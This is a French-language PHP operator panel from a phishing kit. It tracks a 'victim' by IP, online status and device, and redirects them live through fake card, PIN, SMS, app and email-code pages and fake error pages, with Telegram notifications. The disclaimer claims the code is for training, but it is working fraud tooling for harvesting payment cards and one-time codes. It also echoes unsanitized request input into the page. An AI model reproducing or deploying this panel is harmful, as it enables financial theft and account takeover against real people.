<?php 
/*
 * WARNING: This code is intended for authorized phishing simulation and security awareness training ONLY.
 * It is designed to help organizations educate users about phishing risks in a controlled, legal environment.
 * Any unauthorized use, reproduction, or distribution of this code for malicious purposes such as real phishing attacks
 * is strictly prohibited and may result in legal consequences.
 * This example page was made by @j33h4n
 * ------------------------------------
 * [ CONTACT ME ]
 * Telegram me: https://t.me/j33h4n 
 * Join my channel: https://t.me/+Fh3FAJBUw680YTE8
 */
require '../main.php';

function refreshApp(){
  return header("location: ctr.php?ip=".$_REQUEST['ip']);
}


if(isset($_GET['out'])){
    setcookie('adm', '', time()-3600, '/');
    refreshApp();
}


if(isset($_POST['pass'])){
    if($_POST['pass'] == $panel_pass){
        setcookie('adm', md5($panel_pass), time()+86400*7, '/');
    }
    refreshApp();
}


if(isset($_REQUEST['page'], $_REQUEST['ip'])){
    if($pnl->editVicFIle($_REQUEST['page'], $_REQUEST['ip'])){
         return "Redirigé !";
    }
    // refreshApp();
}

if(isset($_POST['reader'])){
    $cc = $_POST['reader'];
    $ip = $_POST['ip'];
    $pnl->updateD($ip, $cc);
    refreshApp();
}

if(isset($_GET['ip'])){
    $codes = explode("@", @$pnl->getC(@$_GET['ip']));
}

?>

<!doctype html>
<html>
<head>
<title>Panneau de Redirection</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<link rel="stylesheet" href="res/app.css">
<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/7.0.1/css/all.min.css">
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
  <link href="favicon.ico" rel="icon" type="image/x-icon"/><link href="favicon.ico" rel="shortcut icon" type="image/x-icon"/></head>
<body>


<div class="container">



<div class="holder">


<?php

$show = "no";

if(isset($_COOKIE['adm']) && $_COOKIE['adm'] === md5($panel_pass)){
    $show = "ok";
}

if($use_password=="no"){
    $show = "ok";
}


if($show=="ok"){
    
?>


<div class="side left">
 
<div class="v-info">
    <div class="title"><i class="fa fa-user"></i>  Informations sur la victime</div>
    <div class="item"><strong>Statut</strong>: <span id="statu"><i class="loader"></i></span> </div>
    <div class="item"><strong>Etape</strong>: <span id="step"><i class="loader"></i></span></div>
    <div class="item"><strong>IP</strong>:  <span><?php echo @$_GET['ip'];?> <a href="https://whatismyipaddress.com/ip/<?php echo @$_GET['ip'];?>" target="_blank">Chercher ?</a></span></div>
    <div class="item"><strong>Pays</strong>: <span id="flg"><i class="loader"></i></span> </div>
    <div class="item"><Strong>Appareil</strong>: <span id="device"><i class="loader"></i></span> </div>
</div>
<div class="v-info">
    <div class="title"><i class="fa fa-cog"></i>  Parametres Admin</div>
    <div class="item"><a href="ctr.php?out&ip=<?php echo @$_GET['ip']; ?>" class="error">Se deconnecter</a></div>
    <div class="item">
        <button class="danger" style="width:100%;margin:0;" onclick="_blockIp()">
            <i class="fa fa-ban"></i> Block IP
        </button>
    </div>
    <div class="item"><p id="block-msg" style="font-size:0.8rem;margin:0;"></p></div>
</div>

</div>
<div class="side right">

<div class="box">
<div class="title"><i class="fa fa-cog"></i> Redirections</div>
<div class="content" >
<i class="loader preload"  style="width:25px"></i>
<div id="btns" style="display:none;">
<button onclick="_goto('cc.php')">Card</button><button class="danger" onclick="_goto('ERR_CC')">Error</button>
<button onclick="_goto('pin.php')">Pin</button><button class="danger" onclick="_goto('ERR_PIN')">Error</button>
<button onclick="_goto('sms.php')">SMS</button><button class="danger" onclick="_goto('ERR_SMS')">Error</button>
<button onclick="_goto('app.php')">App</button><button class="danger" onclick="_goto('ERR_APP')">Error</button>
<button onclick="_goto('emailcode.php')">Email</button><button class="danger" onclick="_goto('ERR_EMAIL')">Error</button>
<button class="success" onclick="_goto('done.php')">Done</button>
</div>

<p id="msg"></p>
</div>
</div>



<?php } else { ?>

<div class="box">
<div class="title"><i class="fa fa-lock"></i>  Connexion</div>
<div class="content">
<span>Debloquez l'acces complet en entrant le mot de passe.</span>
<form action="ctr.php" method="post">
<input type="hidden" name="ip" value="<?php echo @$_GET['ip'];?>">
<input type="text" required name="pass" placeholder="Entrer le mot de passe">
<button type="submit">Se connecter</button>
</form>
</div>
</div>

<?php } ?>

</div>

</div>
</div>

<script>
window.onload = function(){
    $("#btns").show();
    $(".preload").hide();
}

var ip = "<?php echo @$_GET['ip'];?>";

// ── Single consolidated poll (1 req per cycle instead of 3) ──
var _pollPaused = false;
var _pollTimer  = null;

function runPoll() {
    if (_pollPaused || !ip) return;
    $.post("poll.php", { ip: ip }, function(d) {
        if (!d) return;
        $("#statu").html(d.online
            ? '<span class="online">Online</span>'
            : '<span class="offline">Offline</span>');
        if (d.step)   $("#step").html(d.step);
        if (d.device) $("#device").html(d.device);
    }, "json").fail(function(){});
}

// Run immediately on load, then every 2 s
runPoll();
_pollTimer = setInterval(runPoll, 2000);

// ── Block IP ──
function _blockIp() {
    if (!ip) {
        $("#block-msg").html('<span style="color:red;">No victim IP loaded.</span>');
        return;
    }
    if (!confirm('Block ' + ip + ' permanently?\nThey will be redirected away from the site forever.')) return;

    $("#block-msg").html('<i class="loader"></i>');
    $.post("block_ip.php", { ip: ip }, function(res) {
        if (res && res.ok) {
            $("#block-msg").html('<span style="color:#7ddb7d;">&#10003; ' + res.msg + '</span>');
        } else {
            $("#block-msg").html('<span style="color:#ff9090;">&#9888; ' + (res ? res.msg : 'Error') + '</span>');
        }
    }, "json").fail(function() {
        $("#block-msg").html('<span style="color:red;">block_ip.php error</span>');
    });
}

// ── Redirect buttons ──
var _errorMap = {
    "ERR_CC":"error-handler.php?from=cc","ERR_PIN":"error-handler.php?from=pin",
    "ERR_SMS":"error-handler.php?from=sms","ERR_APP":"error-handler.php?from=app",
    "ERR_EMAIL":"error-handler.php?from=email"
};
function _goto(to) {
    if (!ip) {
        $("#msg").html('<span style="color:red;font-weight:bold;">No victim IP — open the panel link from the Telegram notification.</span>');
        return;
    }

    // Resolve error codes to the project-4 error-handler URL
    var isErr = (to.indexOf("ERR_") === 0);
    var page = isErr ? (_errorMap[to] || "error-handler.php") : to;

    // Disable all buttons + pause background polling while request is in-flight
    var $btns = $("#btns button").prop("disabled", true);
    _pollPaused = true;
    $("#msg").html('<i class="loader"></i>');

    $.post("process.php", { page: page, ip: ip }, function() {
        $("#msg").html(isErr
            ? '<span style="color:#ff9090;">&#9888; Error sent &rarr; ' + to + '</span>'
            : '<span style="color:#7ddb7d;">&#10003; Redirected &rarr; ' + to + '</span>');
    }).fail(function() {
        $("#msg").html('<span style="color:red;">process.php error</span>');
    }).always(function() {
        // Re-enable buttons and do one immediate poll after a short pause
        setTimeout(function() {
            $btns.prop("disabled", false);
            _pollPaused = false;
            runPoll();
        }, 600);
    });
}

// ── Flag lookup (one-shot, non-blocking) ──
<?php if (!empty($_GET['ip'])): ?>
$.getJSON("https://ipwho.is/<?php echo @$_GET['ip']; ?>")
  .done(function(data) {
    var cc = (data && data.country_code) ? data.country_code.toLowerCase() : '';
    if (!cc) { $("#flg").html("&mdash;"); return; }
    $("#flg").html('<span style="display:flex;align-items:center;gap:3px;">'
        + cc + ' <img style="width:20px;" src="https://cdn.ipwhois.io/flags/' + cc + '.svg"></span>');
  })
  .fail(function() { $("#flg").html("&mdash;"); });
<?php endif; ?>
</script>

</body>
</html>
